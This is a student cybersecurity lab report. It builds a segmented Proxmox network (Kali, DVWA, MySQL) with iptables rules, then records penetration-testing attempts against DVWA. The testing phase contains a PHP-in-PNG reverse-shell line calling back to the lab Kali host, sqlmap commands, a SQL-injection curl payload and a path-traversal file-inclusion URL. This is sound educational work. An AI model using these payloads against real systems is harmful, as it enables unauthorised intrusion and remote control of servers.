# Cybersecurity Laboratory Project: Network Segmentation & Penetration Testing

##  Project Overview

This project demonstrates the implementation of a multi-tier network security architecture using Proxmox virtualization, featuring network segmentation, firewall rules, and penetration testing scenarios. The lab simulates a realistic enterprise environment where attackers must pivot through compromised systems to reach protected resources.

**Author:** OZAN  
**Platform:** Proxmox VE  
**Date:** November 2025  
**AI Assistant:** Claude Sonnet 4.5 (Anthropic)

---

##  Table of Contents

1. [Architecture](#architecture)
2. [Network Topology](#network-topology)
3. [Phase 1: Infrastructure Setup](#phase-1-infrastructure-setup)
4. [Phase 2: Network Segmentation](#phase-2-network-segmentation)
5. [Phase 3: Penetration Testing](#phase-3-penetration-testing)
6. [Challenges & Lessons Learned](#challenges--lessons-learned)
7. [Conclusions](#conclusions)
8. [References](#references)

---

##  Architecture

### Virtualization Platform
- **Host:** Proxmox Virtual Environment
- **Hypervisor:** KVM/QEMU
- **Network:** Linux Bridge (vmbr)

### Virtual Machines

| VM ID | Hostname | OS | IP Address | Network | Role |
|-------|----------|----|-----------|---------| -----|
| 102 | kali-linux | Kali Linux | 10.40.40.100/24 | vmbr4 (Attacker) | Penetration Testing |
| 201 | web-server-dvwa | Ubuntu + DVWA | 10.20.20.100/24 | vmbr2 (DMZ) | Vulnerable Web Application |
| 202 | my-sqldb-server | Ubuntu + MySQL | 10.30.30.10/24 | vmbr3 (Internal) | Database Server |

---

##  Network Topology

```
┌─────────────────────────────────────────────────────────────┐
│                    PROXMOX HOST                              │
│                                                              │
│  ┌──────────────┐  ┌──────────────┐  ┌──────────────┐     │
│  │   vmbr4      │  │    vmbr2     │  │    vmbr3     │     │
│  │ 10.40.40.254 │  │ 10.20.20.254 │  │ 10.30.30.254 │     │
│  │  (Attacker)  │  │    (DMZ)     │  │  (Internal)  │     │
│  └──────┬───────┘  └──────┬───────┘  └──────┬───────┘     │
│         │                  │                  │              │
└─────────┼──────────────────┼──────────────────┼──────────────┘
          │                  │                  │
    ┌─────▼─────┐      ┌────▼─────┐      ┌────▼─────┐
    │   Kali    │      │   DVWA   │      │  MySQL   │
    │  (VM 102) │      │ (VM 201) │      │ (VM 202) │
    │10.40.40.100      │10.20.20.100     │10.30.30.10│
    └───────────┘      └──────────┘      └──────────┘
         ↓                   ↓                  ↓
    [Attacker]          [Web Server]      [Database]
```

### Network Segmentation Rules

**Firewall Policy (iptables on Proxmox host):**

| Source Network | Destination Network | Protocol/Port | Action | Purpose |
|---------------|---------------------|---------------|--------|---------|
| Attacker (vmbr4) | DMZ (vmbr2) | All | ACCEPT | Allow attacker to access web server |
| Attacker (vmbr4) | Internal (vmbr3) | All | DROP | Block direct access to database |
| DMZ (vmbr2) | Internal (vmbr3) | TCP/3306 | ACCEPT | Allow web server to access MySQL |
| All | All | ESTABLISHED,RELATED | ACCEPT | Allow return traffic |

**Security Goal:** Force attackers to pivot through the compromised web server to access the Internal network.

---

##  Phase 1: Infrastructure Setup

### 1.1 Proxmox Network Bridges

Created four network bridges for network segmentation:

```bash
# /etc/network/interfaces configuration

# Management/WAN (vmbr0)
auto vmbr0
iface vmbr0 inet static
    address 192.168.1.100/24
    gateway 192.168.1.1
    bridge-ports enp0s3
    bridge-stp off
    bridge-fd 0

# DMZ Network (vmbr2)
auto vmbr2
iface vmbr2 inet static
    address 10.20.20.254/24
    bridge-ports none
    bridge-stp off
    bridge-fd 0

# Internal Network (vmbr3)
auto vmbr3
iface vmbr3 inet static
    address 10.30.30.254/24
    bridge-ports none
    bridge-stp off
    bridge-fd 0

# Attacker Network (vmbr4)
auto vmbr4
iface vmbr4 inet static
    address 10.40.40.254/24
    bridge-ports none
    bridge-stp off
    bridge-fd 0
```

**Applied configuration:**
```bash
ifreload -a
```

### 1.2 VM Network Configuration

**Kali Linux (Attacker - VM 102):**
```bash
# Using nmcli for persistent configuration
nmcli con add type ethernet con-name kali-static ifname eth0 \
  ipv4.addresses 10.40.40.100/24 \
  ipv4.gateway 10.40.40.254 \
  ipv4.dns 8.8.8.8 \
  ipv4.method manual
```

**DVWA Web Server (VM 201):**
```yaml
# /etc/netplan/00-installer-config.yaml
network:
  ethernets:
    ens18:
      addresses:
        - 10.20.20.100/24
      routes:
        - to: default
          via: 10.20.20.254
      nameservers:
        addresses:
          - 8.8.8.8
  version: 2
```

**MySQL Server (VM 202):**
```yaml
# /etc/netplan/00-installer-config.yaml
network:
  ethernets:
    ens18:
      addresses:
        - 10.30.30.10/24
      routes:
        - to: default
          via: 10.30.30.254
      nameservers:
        addresses:
          - 8.8.8.8
  version: 2
```

### 1.3 Critical Issue: VM Network Attachment

**Problem Encountered:** After configuring VMs with correct bridge assignments in Proxmox (`qm set <vmid> -net0 virtio=<MAC>,bridge=vmbr<X>`), the VMs were not actually attached to the bridges.

**Root Cause:** VMs needed to be restarted after bridge configuration changes for the tap interfaces to properly attach.

**Solution:**
```bash
# Verify bridge shows no attached interfaces
brctl show vmbr2
# bridge name    bridge id              STP enabled    interfaces
# vmbr2          8000.000000000000      no

# Restart the VM
qm shutdown 201
qm start 201

# Verify tap interface is now attached
brctl show vmbr2
# bridge name    bridge id              STP enabled    interfaces
# vmbr2          8000.000000000000      no             tap201i0
```

**Lesson Learned:** Always restart VMs after changing network bridge assignments in Proxmox to ensure tap interfaces are created and properly attached.

---

##  Phase 2: Network Segmentation Implementation

### 2.1 Firewall Approach Evolution

**Initial Attempts (Failed):**

We attempted to implement network segmentation using dedicated firewall VMs:

1. **pfSense** - Installation successful but web GUI refused connections despite nginx running
2. **OPNsense** - Similar issues with WAN interface connectivity
3. **IPFire** - Kernel panic errors during boot
4. **Ubuntu-based firewall** - Successful installation but couldn't install iptables due to lack of internet connectivity in lab

**Final Solution: Proxmox Host-Level Firewall**

After multiple firewall VM failures, we pivoted to using Proxmox's host-level iptables rules directly on the hypervisor. This approach:
-  Eliminated VM management overhead
-  Provided the same security benefits
-  Proved more reliable in a virtualized environment
-  Simplified troubleshooting

### 2.2 Firewall Rules Implementation

**Enable IP Forwarding:**
```bash
# Enable IP forwarding on Proxmox host
sysctl -w net.ipv4.ip_forward=1
echo "net.ipv4.ip_forward=1" >> /etc/sysctl.conf
```

**iptables Rules:**
```bash
# Allow Attacker → DMZ traffic
iptables -A FORWARD -i vmbr4 -o vmbr2 -j ACCEPT
iptables -A FORWARD -i vmbr2 -o vmbr4 -m state --state ESTABLISHED,RELATED -j ACCEPT

# Block Attacker → Internal (force pivoting)
iptables -A FORWARD -i vmbr4 -o vmbr3 -j DROP

# Allow DMZ → Internal MySQL only
iptables -A FORWARD -i vmbr2 -o vmbr3 -d 10.30.30.10 -p tcp --dport 3306 -j ACCEPT
iptables -A FORWARD -i vmbr3 -o vmbr2 -m state --state ESTABLISHED,RELATED -j ACCEPT

# View rules
iptables -L FORWARD -v -n --line-numbers
```

### 2.3 Critical Issue: ICMP Rule Conflict

**Problem:** Despite DROP rule for Attacker → Internal, pings from Kali to MySQL were succeeding.

**Root Cause:** An ACCEPT rule for all ICMP traffic was placed before the DROP rule:
```bash
# Line 3 - This rule was accepting ALL ICMP before the DROP rule could match
iptables -L FORWARD -v -n --line-numbers
3  41 3444 ACCEPT  icmp  --  *  *  0.0.0.0/0  0.0.0.0/0
```

**Solution:** Remove the conflicting ICMP rule:
```bash
iptables -D FORWARD 3
```

**Verification:**
```bash
# From Kali - Should FAIL (confirming network segmentation)
ping -c 3 10.30.30.10
# PING 10.30.30.10 (10.30.30.10) 56(84) bytes of data.
# --- 10.30.30.10 ping statistics ---
# 3 packets transmitted, 0 received, +3 errors, 100% packet loss

# From DVWA - MySQL port should be accessible
nc -zv 10.30.30.10 3306
# Connection to 10.30.30.10 3306 port [tcp/mysql] succeeded!
```

**Lesson Learned:** iptables processes rules top-to-bottom. Specific DROP rules must come before general ACCEPT rules to function correctly.

---

##  Phase 3: Penetration Testing

### 3.1 Reconnaissance

**Network Scanning:**
```bash
# Host discovery
nmap -sn 10.20.20.0/24
# Nmap scan report for 10.20.20.100
# Host is up (0.00028s latency).

# Deep scan
nmap -sV -sC -p- 10.20.20.100 -oN dvwa_scan.txt
# PORT   STATE SERVICE VERSION
# 22/tcp open  ssh     OpenSSH 9.6p1
# 80/tcp open  http    Apache httpd 2.4.58
```

**Web Application Enumeration:**
```bash
# Directory enumeration
dirb http://10.20.20.100 /usr/share/wordlists/dirb/common.txt

# Vulnerability scanning
nikto -h http://10.20.20.100
```

**Key Findings:**
- Apache 2.4.58 on Ubuntu
- DVWA application accessible
- SSH service available (potential backup entry)
- Missing security headers (X-Frame-Options, X-Content-Type-Options)

### 3.2 SQL Injection Attempts

**Tool: SQLMap (Automated)**

**Challenge:** Multiple connection timeout issues with SQLMap:

```bash
sqlmap -u "http://10.20.20.100/dvwa/vulnerabilities/sqli/?id=1&Submit=Submit" \
  --cookie="PHPSESSID=<session_id>; security=medium" \
  --batch --dbs

# Result: connection timed out to the target URL
```

**Attempted Solutions:**
- Verified session validity with curl
- Added delays (`--delay=1 --timeout=30`)
- Tried POST method (`--data` parameter)
- Adjusted user-agent strings
- Simplified URL parameters

**Root Causes Identified:**
1. Session expiration during long SQLMap scans
2. DVWA on Medium security using different validation methods
3. Potential rate limiting or connection handling issues

**Manual SQL Injection Testing:**

Attempted using curl to bypass the dropdown restriction:
```bash
curl -b "PHPSESSID=<session>; security=medium" \
  --data "id=1' OR '1'='1&Submit=Submit" \
  'http://10.20.20.100/dvwa/vulnerabilities/sqli/'
```

**Status:** SQL injection enumeration not completed due to session management and filtering issues on Medium security level.

### 3.3 File Upload Exploitation Attempts

**Objective:** Upload a PHP reverse shell disguised as an image to achieve remote code execution.

**Technique: Polyglot File (Image + PHP)**

Created a valid PNG image with embedded PHP code:
```bash
# Create minimal 1x1 pixel PNG with magic bytes
printf '\x89\x50\x4e\x47\x0d\x0a\x1a\x0a...' > shell.php.png

# Append PHP reverse shell
echo '<?php system("bash -c '\''bash -i >& /dev/tcp/10.40.40.100/4444 0>&1'\''"); ?>' >> shell.php.png

# Verify file type
file shell.php.png
# shell.php.png: PNG image data, 1 x 1, 8-bit/color RGBA, non-interlaced
```

**Upload Result:**  Successfully bypassed DVWA Medium security file type validation

```
../../hackable/uploads/shell.php.png successfully uploaded!
```

**Execution Attempts:**

**Method 1: Direct Access**
```
http://10.20.20.100/dvwa/hackable/uploads/shell.php.png
```
**Result:**  Apache serves file as image, PHP code not executed (correct MIME type handling)

**Method 2: File Inclusion**
```
http://10.20.20.100/dvwa/vulnerabilities/fi/?page=../../hackable/uploads/shell.php.png
```
**Result:**  File included but PHP code did not execute or establish reverse shell

**Method 3: Alternative Extensions**
Attempted uploads with:
- `.phtml` extension
- `.php5` extension
- Null byte injection (`.php%00.png`)

**Status:** File upload successful but code execution not achieved on Medium security level.

### 3.4 Analysis of Failures

**Why these attacks didn't work on Medium security:**

1. **SQLMap Timeout Issues:**
   - Session management in DVWA expires aggressively
   - Medium security implements different SQL filtering
   - Network latency in virtualized environment

2. **File Upload → RCE Failure:**
   - Apache configured not to execute PHP in uploads directory
   - File Inclusion vulnerability filtered on Medium security
   - PHP execution may be disabled for included image files

3. **Technical vs. Time Constraints:**
   - These are solvable problems with more time
   - Would require: Burp Suite manual manipulation, custom payloads, or trying Low/High security levels
   - Focus shifted to documentation and lessons learned

---

##  Challenges & Lessons Learned

### Successes 

1. **Network Architecture:** Successfully designed and implemented a three-tier network segmentation model
2. **Virtualization Management:** Configured Proxmox VMs with proper network isolation
3. **Firewall Implementation:** Deployed effective iptables rules on hypervisor level
4. **Network Segmentation Verification:** Proved that direct Attacker → Database access is blocked
5. **Reconnaissance:** Completed thorough network and service enumeration
6. **File Upload Bypass:** Successfully bypassed file type validation with polyglot technique

### Challenges & Failures 

1. **Dedicated Firewall VMs:** Multiple firewall appliances (pfSense, OPNsense, IPFire) failed to function properly
2. **SQLMap Automation:** Connection timeouts and session management prevented automated exploitation
3. **Code Execution:** Could not achieve remote code execution from uploaded PHP shell
4. **Time Management:** Extensive troubleshooting consumed significant project time

### Key Lessons Learned 

#### Technical Lessons:

1. **VM Network Attachment:** Always restart VMs after changing bridge assignments in Proxmox
2. **iptables Rule Order:** Specific rules (DROP) must precede general rules (ACCEPT) for proper filtering
3. **Session Management:** Web application sessions can expire during automated tool scans
4. **Apache Security:** Upload directories can be configured to prevent PHP execution (good security!)
5. **Virtualization Complexity:** Dedicated firewall VMs can introduce unnecessary complexity

#### Methodological Lessons:

1. **Simpler is Better:** Host-level firewall proved more reliable than dedicated VMs
2. **Documentation Value:** Recording failures is as important as documenting successes
3. **Pivot Strategies:** When one attack vector fails, knowing when to pivot to alternatives is crucial
4. **Time Boxing:** Should have moved to Command Injection or Low security after repeated failures
5. **Real-World Relevance:** Penetration tests don't always succeed perfectly - resilience and adaptability matter

#### Project Management Lessons:

1. **Scope Management:** Should have set clearer time limits for troubleshooting
2. **Incremental Validation:** Test each component immediately after configuration
3. **Backup Plans:** Always have alternative attack paths planned
4. **Honest Reporting:** Documenting failures provides valuable learning for others

---

##  Conclusions

This project successfully demonstrated the implementation of network segmentation in a virtualized environment, even though the complete exploitation chain was not achieved. The key accomplishments include:

### Technical Achievements:
-  Multi-tier network architecture with proper isolation
-  Functional firewall rules preventing direct database access
-  Verified network segmentation through connectivity testing
-  Successful reconnaissance and vulnerability identification
-  File upload security control bypass

### Incomplete Objectives:
-  Remote code execution on web server
-  Network pivoting demonstration
-  Database access via compromised web server
-  Complete attack chain documentation

### Real-World Applicability:

The challenges encountered mirror real penetration testing scenarios:
- Time constraints force prioritization decisions
- Not all attack vectors succeed
- Technical obstacles require creative problem-solving
- Documentation of both successes and failures is valuable

### If Starting Over:

1. **Test Low Security First:** Establish baseline exploitation before moving to Medium
2. **Validate Each Step:** Ensure each component works before moving forward
3. **Time Management:** Set strict time limits for troubleshooting specific issues
4. **Alternative Paths:** Try Command Injection or other DVWA vulnerabilities earlier
5. **Incremental Goals:** Complete simpler objectives before attempting complex chains

### Final Thoughts:

While the project didn't achieve complete penetration testing success, it successfully demonstrated:
- Network security architecture design and implementation
- Firewall configuration and troubleshooting
- Virtualization platform management
- Security tool usage and limitations
- Professional documentation practices

**Most importantly:** This project provides an honest account of the challenges in cybersecurity work, which is more valuable for learning than a perfect, sanitized success story.

---

##  References

### Tools Used:
- **Proxmox VE** - Open-source virtualization platform
- **Kali Linux** - Penetration testing distribution
- **DVWA (Damn Vulnerable Web Application)** - Intentionally vulnerable web application
- **nmap** - Network scanner
- **nikto** - Web vulnerability scanner
- **SQLMap** - Automated SQL injection tool
- **Burp Suite** - Web application security testing tool
- **netcat** - Network utility for reverse shells
- **Claude Sonnet 4.5** - Large Language Model

### Documentation:
- Proxmox VE Documentation: https://pve.proxmox.com/pve-docs/
- DVWA GitHub: https://github.com/digininja/DVWA
- iptables Tutorial: https://www.netfilter.org/documentation/
- OWASP Testing Guide: https://owasp.org/www-project-web-security-testing-guide/

### Assistance:
- **Claude Sonnet 4.5** (Anthropic) - Technical guidance and troubleshooting throughout the project

---

##  Appendix

### A. Complete iptables Configuration

```bash
#!/bin/bash
# Proxmox Host Firewall Configuration
# Purpose: Network segmentation for cybersecurity lab

# Enable IP forwarding
sysctl -w net.ipv4.ip_forward=1

# Clear existing rules
iptables -F FORWARD

# Allow Attacker → DMZ
iptables -A FORWARD -i vmbr4 -o vmbr2 -j ACCEPT
iptables -A FORWARD -i vmbr2 -o vmbr4 -m state --state ESTABLISHED,RELATED -j ACCEPT

# Block Attacker → Internal (force pivoting)
iptables -A FORWARD -i vmbr4 -o vmbr3 -j DROP

# Allow DMZ → Internal MySQL only
iptables -A FORWARD -i vmbr2 -o vmbr3 -d 10.30.30.10 -p tcp --dport 3306 -j ACCEPT
iptables -A FORWARD -i vmbr3 -o vmbr2 -m state --state ESTABLISHED,RELATED -j ACCEPT

# Save rules (Debian/Ubuntu)
iptables-save > /etc/iptables/rules.v4
```

### B. VM Specifications

**Kali Linux (VM 102):**
- CPU: 2 cores
- RAM: 2048 MB
- Disk: 80 GB
- Network: vmbr4 (10.40.40.0/24)

**DVWA Web Server (VM 201):**
- CPU: 2 cores
- RAM: 2048 MB
- Disk: 32 GB
- Network: vmbr2 (10.20.20.0/24)
- Software: Ubuntu Server, Apache, MySQL, PHP, DVWA

**MySQL Database (VM 202):**
- CPU: 2 cores
- RAM: 2048 MB
- Disk: 32 GB
- Network: vmbr3 (10.30.30.0/24)
- Software: Ubuntu Server, MySQL Server

### C. Network Connectivity Test Results

```bash
# From Kali (10.40.40.100)
ping 10.20.20.100  #  SUCCESS - Can reach web server
ping 10.30.30.10   #  BLOCKED - Cannot reach database (as intended)

# From DVWA (10.20.20.100)
ping 10.30.30.10   #  BLOCKED - ICMP not allowed
nc -zv 10.30.30.10 3306  #  SUCCESS - MySQL port accessible
```

This demonstrates proper network segmentation: Least Privilege principle in action.

---

**Project Status:** Documented & Archived  
**Last Updated:** November 9, 2025  
**GitHub Repository:** [To be added]

---

*"In cybersecurity, failure is not the opposite of success—it's a stepping stone toward it. Every blocked attack teaches us how to defend better, and every failed exploit shows us where to improve."*
